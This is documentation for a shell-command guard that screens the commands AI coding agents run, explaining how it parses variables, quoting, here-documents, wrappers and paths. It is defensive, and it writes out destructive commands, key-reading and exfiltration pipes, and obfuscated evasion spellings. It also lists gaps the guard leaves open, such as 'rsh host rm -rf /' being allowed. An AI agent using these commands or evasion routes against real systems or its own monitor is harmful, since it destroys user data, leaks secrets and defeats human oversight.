# How a command is read

The rules for shell commands ([rules.md](rules.md)) judge what the shell would do. This page says how a command line is read before
they see it: which spellings count as the same command, and which are not followed. You need it when a verdict surprises you, or to
change the reader. A size limit that is passed is an ask ([limits](rules.md#limits-on-what-is-read)), and what is not read at all is
[listed](rules.md#known-limits) too.

On this page: [variables and groups](#commands-variables-and-groups) · [here-documents and quotes](#here-documents-and-quotes) ·
[what the shell keeps](#the-directory-and-the-variables-that-the-shell-keeps) · [temporary directories](#a-temporary-directory) ·
[spellings](#spellings-of-the-same-command) · [paths and globs](#paths-links-globs-and-the-home-directory) ·
[what counts as a write](#what-counts-as-a-write) · [text that a shell may run](#text-that-the-line-shows-and-a-shell-may-run) ·
[programs that run programs](#programs-that-run-programs) · [searches](#searches-and-secrets-in-a-pipe)

## Commands, variables and groups

- A command inside a one-line control structure (`if ...; then X; fi`, `for ...; do X; done`, `while`, `{ X; }`, `! X`, `time`, a
  one-line function body) is read like the same command alone.
- Inside one command line it follows `cd`, `pushd` and `popd` (`cd ~ && rm -rf Documents` deletes the home directory's
  `Documents`), variables set earlier in that line (`RM=rm; $RM -rf /`, `for d in / b; do rm -rf "$d"; done`), `$'...'` quoting
  and brace lists (`rm -rf {/,}`, `{rm,-rf,/}`).
  - The directory a `cd` went to is not known across two calls.
  - `$'...'` is decoded where the shell reads it as one word, also in the text given to `bash -c`, `bash -lc`, `sh -c` or
    `eval`, so `rm -rf $'\x2f'` gets one verdict in every shape. `$"..."` is read as `"..."` (`rm -rf $"/"` is `rm -rf /`).
  - `sh` is read as bash reads it.
- The value of a variable that stands outside double quotes is also read cut into words, as `bash` cuts it: `x='rm -rf'; $x ~` is
  `rm -rf ~`, and `rm -rf "$x"` names one file. The stricter of the two verdicts counts.
- A variable made of others on the line is followed too (`y=$x`, `t="${b}etc"`, `for d in $dirs`, `o+=f`).
- A variable that is set only where the shell forgets it, in a `( )`, a pipe or a list that goes to the background
  (`D=build && make & rm -rf "$D/"`), is empty afterwards, and an `rm` is judged that way too.
- A variable that is set by a command that may not run (`[ -d x ] && D=x; rm -rf "$D/"`, an `if`, a function) counts as set
  ([known limits](rules.md#known-limits)). So does one that `read` sets at the end of a pipe: `zsh` keeps it, `bash` does not.
- **Functions, arguments and arrays** are filled in where they are used, and the line is then read once more:
  - the arguments of a function that the line defines: `clean() { rm -rf "$1"; }; clean ~` is `rm -rf ~`, also with `$@`, `${1:-x}`,
    `"${@:2}"`, `shift`, a loop over the arguments and a function that calls another one;
  - those of `set -- ...` and of a shell's code (`bash -c 'rm -rf "$1"' _ ~`, also after `find -exec`);
  - the words of an array: `a=(--force); git push "${a[@]}"`, `a+=(...)`, `a[1]=x`, `${a[1]}`, `${a[@]:1}`;
  - `${x%/}`, `${x,,}` and `${x^^}`, and `${x:-other}` when the line has given `x` a value: each counts as `$x`. One difference:
    `rm -rf "$d"` is an ask when the line does not show the value of `d` (`d=$(pwd)`), and `rm -rf "${d%/}"` is allowed.

  The stricter of the two verdicts counts. IntentShield asks when the line written out this way has more than 300,000 characters,
  or eight times the commands, words or substitutions that it reads of a line. It also asks about more than 25 brackets inside each
  other, and about variables made of others with more than 10,000 characters of values.
- A variable set to a value that holds `$HOME` is followed as `~` is (`f=$HOME/.ssh/id_rsa; cat $f`); one set from a command
  (`x=$(echo ~/.ssh/id_rsa); cat $x`) or from the environment is not.
- A parenthesis that is a word of its own (`\(`, `'('`) is read as the shell's own, because many programs hand their words to a
  shell; `echo \( rm -rf / \)` is therefore a deny. A command with a `find` in it is also read with the parenthesis as an argument,
  so `find / \( -type f \) -delete` is one command, and the stricter of the two verdicts counts.
- A `;` that is a word of its own (`\;`, `';'`) is an argument, not the end of the command, so `find / -exec echo {} \; -delete`
  is read to the end and `echo a \; rm -rf /` is an `echo` with five arguments.
  - It still ends a command where the program joins its words with spaces and hands them to a shell: `watch`, `watchexec`,
    `parallel`, `firejail`, `ssh host ...`, `eval`, and the remote-shell clients `autossh`, `rsh`, `rexec`, `plink`, `mosh`,
    `tsh ssh` and `gcloud compute ssh` (`watch echo a \; rm -rf /` is a deny). The other words of those clients are not read:
    `rsh host rm -rf /` is allowed.
  - `sudo -s` and `sudo -i` escape it, so it stays a word there.
- The words a plain `read NAME` is given by `echo`, `printf` or a here-string are the values of its variable
  (`echo ~/.ssh/id_rsa | while read f; do cat "$f"; done` is `cat ~/.ssh/id_rsa`).

## Here-documents and quotes

- The body of a here-document is the text of a file or of a program's input, not commands, also inside `bash -c`, `bash -lc` or
  `sh -c` (how Codex CLI sends every command): `bash -lc "cat > NOTES.md <<'EOF' ... EOF"` gets the verdict of the same command
  alone. A body that a shell runs (`bash <<'EOF'`) is read as commands.
  - A `<<` inside quotes or after `#` does not start a here-document, so it does not hide the lines after it:
    `echo "<<EOF"` followed by a line `rm -rf /` is a deny.
  - A here-string (`<<<`) takes no body, and `<<` inside `$(( ))`, `(( ))`, `$[ ]` or `[[ ]]` is not a here-document.
  - The delimiter is read as the shell reads it: quoted in part or whole, any characters, any length. `<<-` strips leading tabs.
    The terminator is the delimiter alone on its line, and the body starts after the first newline outside quotes.
  - When no terminator line is found, the lines after the operator are read as commands. In a body whose delimiter is quoted no
    line is joined, as in bash: a body line that ends in a backslash does not swallow the terminator. In an unquoted body the
    lines are joined first, so there `E\` on one line and `OF` on the next end an `EOF` body.
  - A here-document written to a file (`cat > deploy.sh <<'EOF'`) is a file being written, whatever the file's name. Only a shell
    as the program (`bash <<'EOF'`, `cat <<EOF | sh`, `sudo bash <<'EOF'`) makes the body commands.
- Single-quoted text is data, also in the text given to `bash -c`, `bash -lc`, `sh -c` or `eval`: a commit message in single
  quotes that names `$(cat ~/.ssh/id_rsa)`, sent through `bash -lc` as Codex CLI sends it, gets the verdict of the same command
  alone.
  - A `$(` or a backtick escaped with a backslash inside double quotes is text to the shell that reads the quotes
    (`echo "\$(x)"`), and a substitution to a shell that is given the string: `bash -c "echo \"\$(rm -rf /)\""` is a deny. A
    pair of backticks is read as one word, like `$(...)`.
- A quoted string with more than one line that a shell is given (`bash -lc '# note` and the command on the next line) is read
  line by line, as that shell reads it: a comment line at its top ends at its newline and does not change the verdict of the
  lines after it.
- A `$(...)`, a backtick pair or a `${...}` expansion inside double quotes has quotes of its own: `echo "$(echo "'")"` and
  `echo "${x:-"'"}"` are each one string, and what
  follows it on the line or on the next is a command. Eight levels are followed. This reader does not know every construct
  a substitution can hold, so when the string would end somewhere else read plainly (at the next `"`), the command is read
  both ways and the stricter verdict counts.

## The directory and the variables that the shell keeps

A relative path is judged from the directory that the `cd`, `pushd` and `popd` before it lead to. Some of them change nothing for
the commands after them:

- one in a `( )`, in a part of a pipe or in a list that goes to the background: `(cd /tmp/w); rm -rf .git` deletes the history of
  the project, and asks;
- one in a comment, and one under a program that moves only itself (`sudo cd /tmp/w`);
- one in the body of a function, until the function is called: then it counts where the call stands.

The same holds for a variable: `D=~; (D=build); rm -rf "$D"` is a deny, and so is `D=~; f() { local D=build; }; f; rm -rf "$D"`.

The line is judged both ways, with these and without, and the stricter verdict counts. A `cd` counts as done when it may fail or may
not run (`[ -d w ] && cd w`), and a variable that only a function sets counts as set also when nothing calls it ([known
limits](rules.md#known-limits)).

### A temporary directory

`tmp=$(mktemp -d); ...; rm -rf "$tmp"` is not asked about, and neither is `trap 'rm -rf "$tmp"' EXIT` after the assignment: the
variable holds a directory that was made a moment ago, or nothing when `mktemp` failed. All of this must hold:

- the assignment is `mktemp -d`, alone or with one plain template (`-t build`, `/tmp/build.XXXXXX`), and it runs in any case: not
  after `||`, in an `if`, a function or a `( )`. After `&&` it counts for the commands that the same `&&` joins;
- nothing else in the line can give the variable a value: no second assignment, `read`, `for`, `eval` or sourced file, no change of
  `PATH` or `IFS`, and nothing whose name is known only when the line runs (`read "$n"`, `declare "$n=..."`, a command `$r`);
- `rm` is given the variable alone and in quotes. `rm -rf "$tmp"/*`, `rm -rf "$tmp/.."` and `rm -rf $tmp` are asked about.

Only the ask is taken away: what is refused when the line is read without this exception stays refused.

## Spellings of the same command

- Spellings the shell reads as nothing are read as nothing:
  - a line continuation (`rm \` and a new line before `-rf /`), a tab, a form feed or vertical tab, `${IFS}` for a space, empty
    quotes or a backslash inside a word (`r''m`, `\rm`),
  - a comment after the command, `$@` or `$()` or `${X:-}` (empty where they stand), a default that is spelled out
    (`${RM:-rm} -rf /` is `rm -rf /`),
  - NUL bytes (bash ignores them in a script),
  - and a long option cut short the way the program accepts it (`git push --del origin main`, `git reset --har`,
    `rm --rec --fo ~`, `chmod --rec 000 /etc`, `sudo --us root rm -rf /`).
  - A backslash that ends the command is dropped as the shell drops it (`rm -rf /\` is `rm -rf /`).
  - A comment ends at its newline, also when it ends in a backslash, and `$IFS` before `#` does not start one. A `;`, `&` or `|`
    inside a comment still starts a command (`echo hi # note; rm -rf /` is a deny), with the comment's quotes taken as text,
    which is stricter than the shell. A `cd` or an assignment in one relaxes nothing after it.
- A `$(...)` inside a word does not end the command (`rm -rf $(pwd) /`), and neither does `$((...))` nor a process substitution
  (`rm -rf $((1)) ~`, `cat <(echo hi) ~/.ssh/id_rsa`). A number before a redirect is an argument unless it is written against the
  operator (`timeout 5 >/dev/null rm -rf ~` is `rm -rf ~`; `2>` is a descriptor), and `<>` is both a read and a write.
- A shell's own options may stand after `-c`: in `bash -c -x 'CODE'`, `sh -c -- 'CODE'` and `bash -c -o pipefail 'CODE'` the
  code is the first word that is no option, also where another program starts the shell (`find ~ -exec bash -c -x 'CODE' \;`).
  - `eval -- CODE` is `eval CODE`, `fish --command` and `fish -C` are read as `-c` is, and `ssh HOST -- COMMAND` as
    `ssh HOST COMMAND`. A shell with only options (`bash -o pipefail`, `bash +H`) reads its input.
- `NAME=value`, `NAME+=value` and `NAME[i]=value` before a command are assignments, so `X+=1 rm -rf ~` is `rm -rf ~`, and
  `coproc NAME { rm -rf ~; }` is read as the group it runs.

## Paths, links, globs and the home directory

- A relative path starts from the working directory of the call: the event's `cwd`, or for a shell call the `workdir` (Codex
  CLI) or `dir_path` (Gemini CLI) it names. So `cat etc/shadow` from `/`, `rm -rf ../../usr` from `/tmp/proj` and
  `rm -rf ../../..` from a project three levels below `/` get the verdict of the absolute path.
  - An event with no absolute directory leaves a relative path a project file, and a `cd` in the command moves the start.
  - A climb (`..`) is made on that directory as the event wrote it, never on the home of the hook: `rm -rf ../../..` from
    `/Users/x/proj` is `rm -rf /` even when the hook runs with `HOME=/data/home/x`.
  - **Resolved from that directory:**
    - the path arguments of a command, whatever the program (`chattr -R +i ../../..`, `dd of=sda` from `/dev`,
      `mkfs.ext4 dev/sda` from `/`, `cp -t sudoers x` from `/etc`, and the file arguments of a shell or an interpreter:
      `python3 script.py id_rsa`, `node app.js id_rsa`, `ruby x.rb id_rsa`, `python3 -m json.tool id_rsa`,
      `bash run.sh id_rsa`);
    - the target of a redirect (`echo x > ../../../dev/sda`); the file tools; and the words of a command that `find -exec`,
      `xargs`, `bash -c`, `eval` or `su -c` runs.
  - **Also resolved:** a file that code given to an interpreter opens in a call that names it (`python3 -c "open('shadow')"` from `/etc`).
  - **Not resolved:** any other path in such code (it is matched as text), a path inside a script file (the file is never read), and a
    directory that an earlier call changed.
- A path is normalised before any rule reads it, in every rule that reads one: the key, startup-file, destroy-list,
  system-path and guard-file rules, the file tools and the path arguments of an MCP tool. `.` segments, repeated slashes and a
  trailing slash go, and `..` is resolved, also above the home directory: `~/../x/.ssh/id_rsa` and `$HOME/../x/.aws/credentials`
  (`x` the user) are the key and the credential file.
- A symbolic link is followed for a path that exists on disk: the real path is read as well as the text, and the stricter verdict
  counts, in the shell rules, the file tools and `apply_patch`.
  - For a glob, or a file that is not there yet, the real path of the directory before the glob is read.
  - A path that only passes through `/tmp`, `/var`, `/etc` (links into `/private` on macOS) or a home behind a link keeps its
    verdict. `rm`, `unlink`, `rmdir`, `mv` and `ln` act on a link itself: `rm -rf h` is allowed, and `rm -rf h/` is read as the
    directory.
  - A link made by an earlier command line is followed once it exists. One made earlier on the same line does not exist yet when
    the line is read (`ln -s ~ h && cat h/x` is covered by the ask on the `ln`).
- The home directory is `~`, `~name`, `$HOME`, `/Users/<name>`, `/home/<name>`, `/root` and `/var/root`, and the home of the
  running user wherever it lies: the `HOME` and `USERPROFILE` of the hook, the home of the user it runs as, the same of an `env`
  the event carries, and the folder that holds `.claude`, `.codex`, `.gemini`, `.cursor` or `.copilot` when the transcript lies
  in one (`/mnt/c/Users/x`, `/workspace`).
  - Their parent (`/data/home`) is protected like `/Users`; `/`, `/tmp` and system directories are never taken for a home.
- A glob made of glob characters alone at the root or home (`/[a-z]*`, `/?`) is read as everything in it, and
  `echo / | xargs rm -rf` is read as `rm -rf /`.
- **A glob with a partial name** that begins at `/`, `~` or `$HOME` (`/us*`, `~/Doc*`, `/[u]sr`, `~/.s*`) is matched part by part
  against the protected paths: the roots, the system directories, the home and its folders. When one matches, `rm -r`, `mv`,
  `find -delete`, `rsync --delete` and `tar --remove-files` give it the verdict of that path.
  - `~/D*` also matches folders of that name that are not the system's, and is denied.
  - A relative glob is a glob in the project and is not read, except after a `cd` to the home (`cd ~ && rm -rf Doc*`).

## What counts as a write

- A command that writes a file is read as a write in each of these forms:
  - A redirect (`>`, `>>`, `&>`, `&>>`), `tee`, `truncate`, `dd of=` (also `dcfldd`, `dc3dd`); the destination of `cp`, `mv`, `install`, `ln`, `rsync` and `scp` (a
    local one; also `-t DIR` and `--target-directory=DIR`, which count the file each source's name makes in `DIR`).
  - An in-place edit: `sed -i` in any option cluster that holds `i` (`-ni`, `-i.bak`, `-Ei`, `--in-place`), `perl` and `ruby` with
    `-i` in any cluster (`-pi`, `-ni`, `-pi.bak`, `-lpi`, `-0777pi`), `gawk -i inplace`.
  - An editor given a file (`vim`, `vi`, `nvim`, `nano`, `emacs`, `ed`, `ex`, with or without batch flags such as `-es`, `-s`,
    `--batch`); `tar -C DIR` and `tar --directory=DIR` when extracting, and the archive a `tar` makes; `unzip -d DIR`; a `find` that
    deletes or runs a command, for its root and for the files that command names.
  - The verdict is the plain write's: a write to an access file (`/etc/sudoers`, `/etc/shadow`, `/etc/passwd`,
    `/etc/ld.so.preload`, `authorized_keys`) is a deny in every form, one to a startup, cron, launchd, systemd, git hook or CI
    file or to a file of the guard asks, and a plain copy or redirect over a key or a cloud credential asks.
    - A form that also reads the file it is given denies there: an in-place edit, an editor, `tee`, `dd` and its variants,
      `tar`, a `find` that runs a command, and `cp -t` onto the directory that holds the key.
    - The tests run every form against each of those paths, in full and relative from the directory that holds the file.
  - Not read, because it is code: a file written by `sed 'w file'`, by an `awk` or `perl` program, by `python3 -c` or by a script.

## Text that the line shows and a shell may run

`echo 'rm -rf ~' | sh` is read as `rm -rf ~`. Between the text and the shell there may be more: a filter (`| sort | sh`), a
loop, a function, a variable, a substitution (`eval "$(echo ...)"`), a file (`echo ... > f; sh ./f`).

When a command line runs a text that it makes, each text that can come to the shell in one of these ways is also judged as a
command, and the reason says so.

- **What counts** is decided for the place of a text: what is printed before a pipe that leads to a shell, inside a substitution, or
  into a file that the line runs, and the values of the variables and the arguments of the functions that are run. In doubt it counts.
- **A file** is told by the last part of its name, so a text written to `a/run.sh` counts when the line runs `b/run.sh`. A copy (`cp`,
  `mv`) and a name that a variable, a loop or a pattern gives (`for f in *.sh; do sh $f; done`) are followed. Upper and lower case count as one name.
- **What does not:** a text that only goes to the screen or to a file that the line does not run (`echo "see ~/.ssh/id_rsa"; eval
  "$(ssh-agent -s)"`), and one that cannot be read as a command. A single message that starts like a sentence (`Adding key ...`) can
  be refused but is not asked about.
- More than 500 such texts, or 100,000 characters of them, is an ask.

`scripts/shell_differential.py` checks this against a real bash each week: it runs about 4,250 generated lines around a harmless marker
in a container without a network. In December 2026 bash ran the marker in 3,870 of them; the guard held 3,747 and allowed 123, all of
them of the kind whose letters change (below).

## Programs that run programs

- The program behind a **wrapper** is the command that is judged, so a deny keeps its verdict in front of any of them. The list
  below has about 90 programs.
  - The wrappers are the programs that run another program, read from the manual pages of coreutils (`env`, `nice`, `nohup`,
    `stdbuf`, `timeout`, `chroot`), util-linux (`chrt`, `flock`, `ionice`, `nsenter`, `runuser`, `script`, `setarch`, `setpriv`,
    `setsid`, `taskset`, `unshare`) and the BSD and macOS base systems (`arch`, `caffeinate`, `lockf`, `sandbox-exec`, `xcrun`).
  - The usual tools around them are `sudo`, `doas`, `pkexec`, `run0`, `su -c`, `sg`, `command`, `builtin`, `exec`, `time`, `watch`, `xargs`,
    `parallel`, `busybox`, `toybox`, `strace`, `ltrace`, `valgrind`, `gdb --args`, `numactl`, `cpulimit`, `prlimit`, `systemd-run`,
    `systemd-inhibit`, `fakeroot`, `proxychains`, `torsocks`, `faketime`, `xvfb-run`, `dbus-run-session`, `firejail`, `bwrap`,
    `screen`, `sshpass`, `ssh-agent`, and the `run` or `exec` subcommand of `uv`, `poetry`, `pipenv`, `pdm`, `hatch`, `rye`, `conda`,
    `bundle`, `direnv`, `mise`, `asdf`, `rbenv`, `pyenv`, `npm`, `pnpm` and `yarn`.
  - Terminal multiplexers, terminals and other programs that start a command are read too:
    - `tmux` with `new-session`, `new-window`, `split-window`, `respawn-pane`, `run-shell`, `display-popup`, `pipe-pane`,
      `send-keys`, `if-shell`, `bind-key`, `-c`, and the commands after `\;`; `zellij run`, also after options of `zellij` itself
      (`zellij -l layout run -- ...`); `osascript -e 'do shell script "..."'` where the command is one written-out string.
    - `uvx`, `gosu`, `su-exec`, `setuidgid`, `runcon`, `chpst`, `dumb-init`, `tini`, `watchexec`, `entr`, `dtach`, `abduco`, `rlwrap`,
      `cgexec`, `xterm`, `uxterm`, `urxvt`, `alacritty`, `konsole`, `gnome-terminal` and `terminator`.
    - The words that such a program is given are still read as the words of an ordinary program: `tmux load-buffer ~/.ssh/id_rsa`,
      `osascript ~/.ssh/id_rsa`, `alacritty --config-file ~/.ssh/id_rsa` and `xterm ~/.ssh/id_rsa` ask, as a program that no rule
      reads does when it is given a key.
    - `osascript` asks when its script runs a command in a form the rules do not read: `do script`, `doShellScript`, `write text`, a
      `do shell script` built from parts (`"rm " & x`, a variable, a parenthesised string) and a script on the standard input (a
      pipe, `<`, a here-document or `-`). A script that does none of those, or that is in a file, is not asked about.
  - An option that takes a value is skipped (`flock -w 5 /tmp/l rm ...`, `taskset -c 0,1 ...`, `stdbuf -o L ...`,
    `bwrap --ro-bind / / ...`),
  - an option that takes the place of an operand is read as that (`runcon -t TYPE cmd` has no context word,
    `dtach -c SOCKET cmd`, `cgexec --sticky -g cpu:x cmd`),
  - a shell text a wrapper runs is read as a command line (`flock f -c '...'`, `script -qc '...'`, `sudo -s ...`,
    `runuser -l u -c '...'`, `watch '...'`, `gnome-terminal -e '...'`, `terminator -e '...'`, `entr -s '...'`),
  - and `ssh host ...` is read as the command the remote shell runs (`ssh host 'rm -rf /'` is a deny).
  - The text after `sqlite3`'s `.shell` or `.system` (or a prefix such as `.sh`), in an argument, a `-cmd` value or a
    here-string, is read as a command line, whatever database it opens: `sqlite3 :memory: '.shell rm -rf /'` is a deny.
    Dot-commands fed to `sqlite3` on its standard input by a pipe, a file or a here-document are not read.
  - `.output`, `.once`, `.save`, `.backup`, `.clone` and `.log` with a file are a write of that file, whatever database is open
    (`sqlite3 x.db '.once ~/.ssh/authorized_keys'` is a deny).
  - The command `find -exec`, `-execdir`, `-ok` and `-okdir` run, and the one `fd -x` runs, is read like `xargs`'s
    (`find . -exec rm -rf / \;` is a deny; `{}` stands for the file found). A `find` that runs a `find` is read three levels
    down and asked about beyond that.
  - Container and cluster wrappers (`docker run`, `docker exec`, `kubectl exec`) are not read: what they run does not run on this
    machine. (The opt-in [infrastructure and database rules](rules.md#the-infrastructure-and-database-rules) do read them.) Neither is
    any other program that runs a command and is not in the list, such as `hyperfine 'cmd'`.
- Text that a shell runs is read as a command wherever the command line says it: the string of `bash -c`, a here-string or
  here-document fed to a shell, what `echo` or `printf` pipes into one, a shell that reads its input by name (`bash /dev/stdin`,
  `. /dev/stdin`, `bash <(echo ...)`), and what `trap`, `alias`, `PS4`, `PROMPT_COMMAND` (also after `export` or `declare`, and
  with `+=`) and `-o ProxyCommand=` of `ssh`, `scp`, `sftp` and `autossh` hold, and the command line in `mosh --ssh=`.
- Text that `echo`, `printf` or a here-string sends to a shell through `cat` or `tee` is read as sent straight to it
  (`echo 'rm -rf ~' | tee log | sh` is a deny). `echo WORDS | xargs sudo` (or `env`, `nohup`, `timeout 5`) is read as `sudo WORDS`;
  `xargs` alone prints the words and is allowed.
- **Code that is given to an interpreter** is read for the commands it starts, the folders it deletes and the files it opens, and each
  gets the verdict of the same command: `python3 -c "import os; os.system('rm -rf ~')"` is `rm -rf ~`,
  `shutil.rmtree('/usr')` is `rm -rf /usr` and `open('.env')` is `cat .env`.
  - Read this way: `os.system`, `os.exec...`, `subprocess` and `shutil.rmtree` in Python, `system` and `exec` in Perl, Ruby and PHP,
    `child_process` and `fs.rmSync(..., {recursive: true})` in Node, and `system` and `"cmd" | getline` in awk; on the command
    line, in a here-string, or in a here-document (`python3 - <<'EOF'`).
  - The code is searched as text. A part that the program works out itself is an unknown value: `subprocess.run('rm -rf ' + d,
    shell=True)` is `rm -rf $d`, an ask, and a command that is put together elsewhere is not seen.
  - A call that stands inside a string or a comment is text, unless the code runs strings (`exec`, `eval`, `compile`), or its
    strings cannot be told apart by their quotes (`s/'//` in Perl, a heredoc in Ruby): then every call counts.
- `parallel 'rm -rf {}' ::: a /` is read as the commands it starts, one for each value, and a word that only prints words is read
  as those: `rm -rf $(echo /)` is `rm -rf /`.
- A function on the same command line that runs its arguments (`run() { "$@"; }`, also after a `shift`, a keyword such as `until`, or
  `sudo` and `timeout`) is read as a wrapper: `run rm -rf ~` is a deny. The body of `for x do ...; done` is read as that of `for x; do` is.

## Searches, and secrets in a pipe

- A `find` that deletes only the files it names (`find ~ -name .DS_Store -delete`, `find ~ -name '*.pyc' -delete`) is read like `rm`
  of those files and allowed under the home directory; asked at a system directory. With only an age, a size, `-empty` or an owner as the test it
  asks at a folder of the home directory and denies at `~`, a root or a system directory.
- A search that skips names does not read the name as a path: in `grep -r --exclude-dir=.ssh x ~`, `grep -r --exclude=id_rsa x ~` and
  `rg -g '!.ssh' x ~` the `.ssh` and `id_rsa` only say what to skip, and each call asks as a search of the home. The path operands
  of the search are read as they always are, so `grep -r x ~/.ssh` is a deny.
- A directory above the home asks for a recursive search whichever way it is spelled: the path and the home are compared by their real
  locations, so `/tmp` and `/private/tmp` on macOS, or a path through a link, are one.
- `cat .env | curl -d @- HOST` and `cat .env | nc HOST 80` ask, and `curl -d "$(cat .env)" HOST` denies.
  - The pipe is judged by the read of `.env`, which asks; making the pipe a deny too would change one decision in the 214-call
    set and so a figure reported for it (see [what the study measured](rules.md#what-the-study-measured-about-these-rules)), and
    it has not been made. A key or a cloud credential piped to the same programs is a deny.
